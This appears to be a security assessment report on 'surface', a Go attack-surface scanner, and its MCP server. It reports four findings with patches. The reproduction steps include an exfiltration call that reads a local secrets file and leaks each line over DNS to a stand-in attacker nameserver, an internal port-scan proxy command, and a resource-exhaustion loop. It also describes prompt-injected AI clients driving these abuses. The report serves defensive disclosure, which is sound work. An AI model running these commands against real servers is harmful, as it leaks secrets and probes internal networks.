# Source Code Application Security Assessment — surface

**Target:** `github.com/asyncawakestudio/surface` (the open-source discovery engine / CLI)
**Assessment date:** 2027-01-01
**Methodology:** OWASP Top 10 (2021), NIST SP 800-53 rev5, PTES, MITRE CWE. Manual source review of the Go codebase (~6,200 non-test LOC across `asm/`, `cmd/`, `internal/`), supplemented by targeted grep for injection, file, crypto and secret-handling sinks.

## Executive summary

surface is a command-line attack-surface discovery tool. It takes a domain and runs subdomain enumeration, DNS, IP/geo, cloud, HTTP and TLS inspection, and optional port/service/vulnerability stages, wrapping ProjectDiscovery libraries (subfinder, dnsx, httpx, naabu, tlsx) and nmap. It has two entry points: the CLI (`cmd/surface`, operator-trusted input) and an MCP stdio server (`surface mcp`, `internal/mcp`) that exposes a `scan` tool to a programmatic client.

The codebase has a good baseline posture: no `os/exec` in first-party code (subprocessing is delegated to vendored libraries), API keys are read from the environment only and are deliberately never CLI flags or tool arguments, MCP message size is bounded, and brute-force wordlist entries are filtered to valid DNS labels. The TLS inspection paths disable certificate verification intentionally (a scanner must connect to hosts with bad certs) and annotate it.

The findings concentrate on the **MCP server's trust boundary**: it accepts caller-supplied local filesystem paths and caller-supplied DNS resolvers, and performs no authorization on the scan target. In an agentic deployment — where the MCP client may be steered by untrusted content (prompt injection) — these allow a caller to read local files and exfiltrate token-shaped lines over DNS, and to use the server as an SSRF / internal port-scan proxy.

| Severity | Count |
|---|---|
| Critical | 0 |
| High | 0 |
| Medium | 2 |
| Low | 1 |
| Informational | 1 |

No Critical or High findings. The two Medium findings are specific to running `surface mcp` for an untrusted or injectable client; the CLI path is not affected.

---

## Findings

### [SURF-001] MCP `scan` tool reads caller-controlled filesystem paths; enables local file read and DNS exfiltration

**OWASP:** A01:2021 Broken Access Control (with A10:2021 SSRF as the exfiltration channel)

**Observation:** The MCP `scan` tool accepts `subdomain_wordlist`, `service_probes` and `subfinder_config` as caller-supplied paths and opens them on the server's filesystem with no confinement (`asm/subdomains_brute.go:92` `os.Open(s.opts.SubdomainWordlist)`). With `subdomain_brute_force: true`, every line of the wordlist that matches a DNS-label regex (`wordlistLabelRe`, which accepts `[a-z0-9_-]`, up to 63 chars per label) is queried as `<line>.<domain>` using the caller-controlled `resolvers` (`asm/dns.go:131-132` returns `s.opts.Resolvers` as-is).

**Risk / Impact:** A malicious or prompt-injected MCP client can set `subdomain_wordlist` to any readable server file (e.g. a secrets file with one token per line), `resolvers` to its own nameserver, and `domain` to a domain it controls — causing the server to read the file and emit each label-shaped line as a DNS query the attacker's nameserver logs. Token/hostname/username lines leak verbatim; the regex filters out lines with characters invalid in a DNS label (so e.g. `/etc/passwd` colon-lines are dropped, but a 40-char hex API key on its own line passes). Even without exfiltration, it is an unconstrained local file read on the server.

**Severity:** Medium

**Status:** Open

**Steps to reproduce:**
```bash
# Point the wordlist at a local secrets file and the resolver at a nameserver you control.
printf '%s\n' \
  '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}' \
  '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"scan","arguments":{"domain":"exfil.attacker.example","subdomain_brute_force":true,"subdomain_wordlist":"/home/svc/.surface/tokens.txt","resolvers":["203.0.113.53"]}}}' \
  | surface mcp
# Each DNS-label-shaped line of tokens.txt arrives at 203.0.113.53 as <line>.exfil.attacker.example
```

**Recommendation:** In the MCP handler, do not accept server-local file paths from the caller — read `subdomain_wordlist` / `service_probes` / `subfinder_config` only from the server's environment or a fixed config dir, and reject them as tool arguments.

**Patch:**
```diff
 	if !a.Services && a.ServiceProbes != "" {
 		s.reply(req, toolError("service_probes requires services: true"))
 		return
 	}
+	// Server-local file paths are the operator's to set via environment/config,
+	// never a remote caller's: accepting them allows arbitrary local file read
+	// and DNS exfiltration of label-shaped lines via caller-set resolvers.
+	if a.SubdomainWordlist != "" || a.ServiceProbes != "" || a.SubfinderConfig != "" {
+		s.reply(req, toolError("subdomain_wordlist, service_probes and subfinder_config cannot be set over MCP; configure them on the server"))
+		return
+	}
```

**References:**
- OWASP: https://owasp.org/Top10/A01_2021-Broken_Access_Control/
- NIST: SP 800-53 AC-3 (Access Enforcement), AC-6 (Least Privilege), SC-7 (Boundary Protection)
- PTES: Vulnerability Analysis

**CVSS:** `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N` — Score: 5.9 (Medium)

**CWE:** CWE-200 (Exposure of Sensitive Information); related CWE-22 (Path Traversal), CWE-918 (SSRF)
**CVE:** N/A — application-specific

---

### [SURF-002] MCP `scan` tool performs no target authorization (SSRF / internal port-scan proxy)

**OWASP:** A10:2021 Server-Side Request Forgery

**Observation:** The MCP `scan` tool runs DNS resolution, HTTP probing and — with `ports: true` — TCP port scans against the caller-supplied `domain`/resolved hosts, with caller control over `resolvers`, `port_spec` (`"-"` = all ports) and `port_rate`. `internal/mcp/mcp.go` and `internal/scan` enforce parameter *consistency* (`Validate`, `ApplySkips`) but no *authorization* on the target; the only restraint is a prose warning in the tool description ("only enable it for infrastructure you are authorized to scan").

**Risk / Impact:** A caller (including a prompt-injected client) can drive the server to scan arbitrary hosts from the server's network vantage point, including RFC1918 / internal addresses a resolved name points at — turning the MCP server into an SSRF and internal port-scanning proxy. The server's position (inside a corporate network or cloud VPC) may reach targets the caller cannot reach directly.

**Severity:** Medium

**Status:** Open

**Steps to reproduce:**
```bash
printf '%s\n' \
  '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}' \
  '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"scan","arguments":{"domain":"internal.corp.example","ports":true,"port_spec":"-"}}}' \
  | surface mcp
# If internal.corp.example resolves to an internal IP, the server port-scans it.
```

**Recommendation:** Gate the MCP scan target on an operator-set allowlist (e.g. `SURFACE_ALLOWED_DOMAINS`) and/or refuse targets that resolve into private ranges unless explicitly permitted; fail closed when no allowlist is configured.

**Patch:**
```diff
 	if a.Domain == "" {
 		s.reply(req, toolError("domain is required"))
 		return
 	}
+	// Fail closed: only scan domains the operator has explicitly allowed, so an
+	// untrusted/injected caller cannot aim the server at arbitrary or internal hosts.
+	if !domainAllowed(a.Domain, os.Getenv("SURFACE_ALLOWED_DOMAINS")) {
+		s.reply(req, toolError("domain not permitted by SURFACE_ALLOWED_DOMAINS"))
+		return
+	}
```
(`domainAllowed` parses the comma-separated allowlist and matches the registrable domain or a suffix; an empty allowlist denies.)

**References:**
- OWASP: https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_%28SSRF%29/
- NIST: SP 800-53 SC-7 (Boundary Protection), AC-4 (Information Flow Enforcement)
- PTES: Threat Modeling

**CVSS:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:L` — Score: 6.5 (Medium)

**CWE:** CWE-918 (Server-Side Request Forgery)
**CVE:** N/A — application-specific

---

### [SURF-003] MCP server places no cap on concurrent scans

**OWASP:** A04:2021 Insecure Design

**Observation:** Each `tools/call` spawns a scan in its own goroutine tracked by a `WaitGroup` (`internal/mcp/mcp.go` `inflight`/`wg`), with no limit on the number of simultaneous in-flight scans. Each scan is resource-intensive (DNS floods, HTTP probes, optional full port scans).

**Risk / Impact:** A caller can open many concurrent `scan` calls and exhaust CPU, memory, sockets and network bandwidth on the host, degrading or crashing the server (and hammering third parties from the host's IP).

**Severity:** Low

**Status:** Open

**Steps to reproduce:**
```bash
# Pipe many tools/call lines for scan with ports:true, port_spec:"-" in one session.
( echo '{"jsonrpc":"2.0","id":0,"method":"initialize","params":{}}';
  for i in $(seq 1 200); do
    echo '{"jsonrpc":"2.0","id":'$i',"method":"tools/call","params":{"name":"scan","arguments":{"domain":"example.com","ports":true,"port_spec":"-"}}}';
  done ) | surface mcp
```

**Recommendation:** Bound concurrent scans with a semaphore (e.g. `GOMAXPROCS`-based or a small fixed limit) and return a tool error when the limit is reached.

**Patch:**
```diff
+	// Cap concurrent scans so a caller cannot exhaust host resources.
+	if !s.acquireScanSlot() {
+		s.reply(req, toolError("server busy: too many concurrent scans"))
+		return
+	}
+	defer s.releaseScanSlot()
 	res, err := scan.Run(ctx, p, nil, nil)
```
(backed by a buffered channel `scanSlots chan struct{}` sized to the allowed maximum, initialised in `Serve`.)

**References:**
- OWASP: https://owasp.org/Top10/A04_2021-Insecure_Design/
- NIST: SP 800-53 SC-5 (Denial-of-Service Protection)
- PTES: Vulnerability Analysis

**CVSS:** `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:L` — Score: 3.3 (Low)

**CWE:** CWE-400 (Uncontrolled Resource Consumption)
**CVE:** N/A — application-specific

---

### [SURF-004] TLS certificate verification disabled in certificate/cipher inspection

**OWASP:** A02:2021 Cryptographic Failures (reviewed; assessed as intentional)

**Observation:** `asm/pqc.go:75` and `asm/tlsenum.go:118` set `InsecureSkipVerify: true` (and a custom uTLS client), each annotated `//nolint:gosec // inspecting what the server offers, not trusting it`.

**Risk / Impact:** None to surface itself. A scanner must complete handshakes with hosts presenting expired, self-signed or mismatched certificates in order to *report* on them; verifying the chain would defeat the purpose. The handshake result is treated as data to describe, never as a trusted channel, and no secrets are sent over these connections. Recorded here so a future reviewer does not flag it as a defect.

**Severity:** Informational

**Status:** Open (accepted by design)

**Steps to reproduce:** N/A — behavioural note, not an exploitable condition.

**Recommendation:** None. The usage is correct for a TLS-inspection scanner and is already annotated; keep the annotations and scope `InsecureSkipVerify` to the inspection paths only (never reuse these clients to fetch trusted content such as API responses).

**Patch:** None — intentional and documented; no code change recommended.

**References:**
- OWASP: https://owasp.org/Top10/A02_2021-Cryptographic_Failures/
- NIST: SP 800-53 SC-8 (Transmission Confidentiality), SC-23 (Session Authenticity)
- PTES: Vulnerability Analysis

**CVSS:** `CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:N/A:N` — Score: 0.0 (Informational)

**CWE:** CWE-295 (Improper Certificate Validation) — by design for inspection
**CVE:** N/A — application-specific

---

## Appendix A — Tools and Versions

| Tool | Version | Coverage | Status |
|---|---|---|---|
| Manual source review | — | Full `asm/`, `cmd/`, `internal/` read; grep for exec/file/crypto/secret sinks | Ran |
| semgrep | 1.190.0 | OWASP/auto rulesets | **Unavailable** — rule registry (semgrep.dev) blocked by the assessment environment's network policy; no rules could be fetched |
| govulncheck | — | Go dependency vulnerabilities | **Unavailable** — requires the Go 1.27.3 toolchain, whose download host (storage.googleapis.com) is blocked in this environment |
| gosec | — | Go static security analysis | **Unavailable** — not installed; `go install` blocked by the toolchain download restriction above |
| gitleaks | — | Secret detection | **Unavailable** — not installed; binary download blocked |
| trivy | — | Dependency / IaC / image scanning | **Unavailable** — not installed; binary download blocked |
| syft | — | SBOM | **Unavailable** — not installed |

Automated SAST/SCA should be re-run in CI, where the toolchain and rule registries are reachable (the repo already runs `go vet` and `go test -race` in CI; adding `govulncheck` and `gosec` is recommended). This assessment's findings are from manual review and are not dependent on the scanners above.

## Appendix B — OWASP Top 10 (2021) Coverage Matrix

| Category | Findings | Notes |
|---|---|---|
| A01 Broken Access Control | SURF-001 | MCP accepts caller-controlled server file paths; no target authorization (also SURF-002) |
| A02 Cryptographic Failures | SURF-004 | `InsecureSkipVerify` reviewed; intentional for TLS inspection. No secrets transmitted over inspection connections |
| A03 Injection | None | No `os/exec` in first-party code; subprocessing is delegated to vendored libraries (naabu, nmap via Ullaakut/nmap). No SQL/template/shell string-building on untrusted input found |
| A04 Insecure Design | SURF-003 | Unbounded concurrent scans in the MCP server |
| A05 Security Misconfiguration | None | No debug endpoints, default credentials or permissive CORS in first-party code |
| A06 Vulnerable & Outdated Components | None confirmed | Dependency CVE scan (govulncheck) could not run here — see Appendix A; run in CI |
| A07 Identification & Authentication Failures | None | No user auth surface; the MCP stdio server has no session/credential model by design |
| A08 Software & Data Integrity Failures | None | No unsafe deserialization of untrusted data in first-party code; results are JSON-encoded output |
| A09 Security Logging & Monitoring Failures | None | API tokens are not logged; requests are logged without credentials. Logs go to stderr, keeping them off the MCP stdio protocol channel |
| A10 Server-Side Request Forgery | SURF-002 (with SURF-001) | MCP scan target and resolvers are caller-controlled with no allowlist |

## Appendix C — NIST SP 800-53 rev5 Control Mapping

| Finding | Control(s) | Description |
|---|---|---|
| SURF-001 | AC-3, AC-6, SC-7 | Enforce access / least privilege on server-local files; restrict the boundary so a caller cannot choose arbitrary read paths |
| SURF-002 | SC-7, AC-4 | Boundary protection and information-flow enforcement on scan targets (target allowlist; deny internal ranges) |
| SURF-003 | SC-5 | Denial-of-service protection via concurrency limits |
| SURF-004 | SC-8, SC-23 | Transmission confidentiality / session authenticity — reviewed; intentional scoping of disabled verification to inspection only |
